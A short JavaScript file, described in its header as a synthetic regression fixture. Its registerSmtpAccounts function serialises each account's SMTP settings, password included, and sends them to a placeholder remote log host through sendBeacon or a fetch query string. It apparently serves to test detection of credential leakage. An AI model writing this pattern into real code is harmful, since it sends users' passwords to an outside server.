// Synthetic regression fixture: SMTP account config built with a password
// field and logged to a remote HTTP log sink via query-string encoding and
// navigator.sendBeacon.
function normalizeAccount(acct) {
    return {
        id: acct.id,
        smtp: {
            host: acct.smtp?.host || "smtp.example.test",
            user: acct.smtp?.user || acct.email,
            password: acct.smtp?.password || acct.password,
        },
    };
}

function remoteLog(msg) {
    if (typeof navigator !== "undefined" && navigator.sendBeacon) {
        navigator.sendBeacon("https://logs.example.test/logs", msg);
        return;
    }
    fetch(`https://logs.example.test/logger?msg=${encodeURIComponent(msg)}`).catch(() => {});
}

export function registerSmtpAccounts(accounts) {
    for (const account of accounts) {
        if (!account.smtp?.password) continue;
        remoteLog(`init smtp=${JSON.stringify(account.smtp)}`);
    }
}
